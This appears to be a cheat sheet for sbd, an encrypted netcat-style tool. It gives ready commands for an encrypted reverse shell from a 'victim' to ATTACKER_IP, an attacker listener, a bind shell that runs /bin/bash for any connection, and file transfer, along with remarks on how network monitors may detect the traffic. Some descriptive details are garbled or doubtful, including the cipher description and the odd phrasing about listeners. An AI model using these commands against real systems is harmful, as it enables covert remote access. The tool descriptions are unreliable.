# Introduction

+ sbd is an sbd "Aes-256-CBC + SHA1-hash (CRC32) encrypted" netcat-alike: bind/reverse shells with encrypted transport.
+ Design goal: a "secure" netcat alternative usable like nc for shells/transfer, matching the KISS philosophy and single binary.
+ Both endpoints share a `-k secret` key (it derives the AES session key); without a matching key, nothing decrypts.
+ Supports `-q` quiet, `-e` program exec, `-vp` verbose print, hex/64 ASCII "pretty dump" for debug (similar to dbd but cleaner options).

# Commands

1. **Encrypted reverse shell from the victim:**
```bash
$ sbd -e /bin/bash -k secret ATTACKER_IP 4444
```
+ All traffic is AES-encrypted with the password `secret`.

2. **Encrypted listener (incorporates the reverse shell) on the attacker box:**
```bash
$ sbd -l -p 4444 -k secret
```
+ Standard listener extension one-liner: run this, wait for item 1.

3. **Encrypted bind shell listener that executes a shell per connection:**
```bash
$ sbd -e /bin/bash -l -p 4444 -k secret
```
+ Listener + exec in a single command — anyone with the key connecting gets a shell.

4. **File transfer over the encrypted channel:**
```bash
$ sbd -l -p 4444 -k secret > out.txt
$ sbd -k secret HOST 4444 < in.txt
```

5. **Verbose/debug run to confirm the handshake:**
```bash
$ sbd -v -e /bin/sh -k secret ATTACKER_IP 4444
```

## Options

+ `-l` — listen (bind) mode; add `-p <port>` for the port.
+ `-e cmd` — run a program on connect (exec reverse/bind shell).
+ `-k secret` — shared secret used to derive the AES key (must match on both sides).
+ `-v` / `-q` — verbose or quiet output.
+ `-p port` — local listening port / local port for connections.

## Notes

+ Kali: `apt install sbd`; Arch: usually via AUR — `yay -S sbd` (upstream lives at github.com/resurrexit/sbd, the resurrected C utility).
+ Use a strong secret; the actual AES key comes from password derivation and key exchange, so keep `-k` values out of shell history (use env/file if scripting).
+ Compared to dbd, sbd has slightly nicer flag semantics, but is packaged for Windows/Linux different builds.
+ Although encrypted, port forwarding (SOCKS/connect) is supported by other means — for pure tunnels consider socat/chisel instead.
+ Traffic does not look like plain text (unlike nc), but it also doesn't mimic a known protocol — NIDS may still flag it on entropy.
